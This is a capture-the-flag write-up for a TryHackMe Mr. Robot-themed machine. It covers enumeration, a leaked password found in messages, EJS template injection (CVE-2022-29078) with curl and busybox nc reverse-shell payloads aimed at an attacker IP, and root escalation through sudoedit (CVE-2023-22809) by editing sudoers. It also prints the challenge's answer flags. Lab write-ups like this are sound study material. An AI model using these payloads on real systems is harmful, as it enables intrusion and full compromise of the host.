
Yet another Mr. Robot themed challenge from TryHackMe.
I was provided with credentials: `Olivia Cortez:olivi8`.
There are three questions to answer.

Let's start with nmap scan - `nmap -A -v -T4 -p- 10.114.142.155`
Results:
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 b9:07:96:0d:c4:b6:0c:d6:22:1a:e4:6c:8e:ac:6f:7d (RSA)
|   256 ba:ff:92:3e:0f:03:7e:da:30:ca:e3:52:8d:47:d9:6c (ECDSA)
|_  256 5d:e4:14:39:ca:06:17:47:93:53:86:de:2b:77:09:7d (ED25519)
80/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: nginx/1.14.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
```

When I visited `http://10.114.142.155`, I was redirected to `cyprusbank.thm`, so I added it to my `/etc/hosts` file.

Then, after visiting webpage I was greeted with information that site is under maintenance. Nothing else. So I ran `dirb 'http://cyprusbank.thm'`.
And I found nothing.

Next I tried vhost enumeration - `gobuster vhost -u "http://cyprusbank.thm" -w /usr/share/wordlists/seclists/Discovery/DNS/namelist.txt --append-domain`. 
I didn't ran it till the end, because I found interesting subdomain - `admin.cyprusbank.thm Status: 302 [Size: 28] [--> /login]`.

I added subdomain to `/etc/hosts` file and went straight to it.
I opened up BurpSuite and added domain to the scope.
There was a login page, so I tried credentials that I was given - `Olivia Cortez:olivi8`.
They worked and I was in.
To answer first question I need to find Tyrell Wellick phone number. On the website there is column with a phone number of a user, but it is blurred.
There was also message sending feature to other team members. So, I thought about grabbing cookie and escalate my privileges.
But it was dead end.
Then, I spotted `/?c=5` parameter in the URL bar.
It was telling how many messages website should show. So, I messed around a little, and when I set `/?c=99` - all messages were shown. One of them stood out - `Gayle Bev: Of course! My password is 'p~]P@5!6;rs558:q'`.

So, I got another credentials, and I logged in as Gayle Bev.
From his account I could read any user's phone number.

**What's Tyrell Wellick's phone number?**
**Answer: 842-029-5701**

Also, the settings page was available, where I could change any user's password.
From earlier, I found in messages that there is a `DEV TEAM` account. So, I changed password and tried to logged in. It didn't worked as I thought.
But I noticed that when changing someone password, the website shows a message - `Password updated to 'password'`.
I took `POST /settings` request to Repeater and messed around with it. It took two body parameters - `name` and `password`. I sent request which included only `name` parameter and an error message appeared in the response.
`ReferenceError: /home/web/app/views/settings.ejs:14`

I googled it up and `ejs` is an extensions for *Embedded JavaScript templates*, so it might be SSTI.
After some research I found out it is related to *EJS, Server side template injection RCE (CVE-2022-29078)*.
I found working payload which required to add `settings` parameter to `POST /settings` request.
The payload looked like this - `settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('curl http://192.168.138.2:8000');//` - and it confirmed SSTI.

Next step was to gain reverse shell.
I went to `revshells.com` and generated busybox revshell payload.
The final payload looked like this - `settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('busybox nc 192.168.138.2 1337 -e sh');//`.
I set up listener and got connection back.
I landed as a `web`.
I upgraded shell:
- `python3 -c 'import pty;pty.spawn("/bin/bash")'`
- `CTRL+Z`
- `stty raw -echo && fg`

I used *find* command to locate `user.txt` file -  `find / -type f -name 'user.txt' 2>/dev/null` and it was in `/home/web/user.txt`.

**What is the user.txt flag?**
**Answer: THM{4lways_upd4te_uR_d3p3nd3nc!3s}**

Now, it was time to vertically escalate privileges to root user.
I started enumerating machine.
I checked for files with SUID bit set, I ran pspy64, and finally after running `sudo -l` I found out that `web` user can run `sudoedit` as `root` without a password. But it must be specific file - `/etc/nginx/sites-available/admin.cyprusbank.thm`.
After some googling I found out about CVE-2023-22809, which allows priv esc with sudoedit.
The versions affected are `1.8.0` through `1.9.12p1`. So, I checked what version was installed on a machine.
`sudoedit -V`
`Sudo version 1.9.12p1`
So, it was vulnerable.
In simple words, this vulnerability allows to choose their editor using environment variables - `SUDO_EDITOR`, `VISUAL`, `EDITOR`. When adding a value to the variable `sudo` uses `--` while parsing them to separate the editor and its arguments from the files to open for editing.
This means that by using `--` in the editor environment we can force to open files other than allowed in the `sudoedit`.
- `export EDITOR="nano -- /etc/sudoers"`
- `sudo sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm`

It opened for me `sudoers` file. At the end of it I added - `web ALL=(ALL) NOPASSWD: ALL` - which allows me to ran every command as `root`. After saving and closing both files, I checked if changes were made, I ran `sudo -l` again, and at the end was `(ALL : ALL) ALL`. So, it worked.

Next, I simply ran `sudo su -` and landed as `root`. Then `cat root.txt` and I got the last flag.

**What is the root.txt flag?**
**Answer: THM{4nd_uR_p4ck4g3s}**


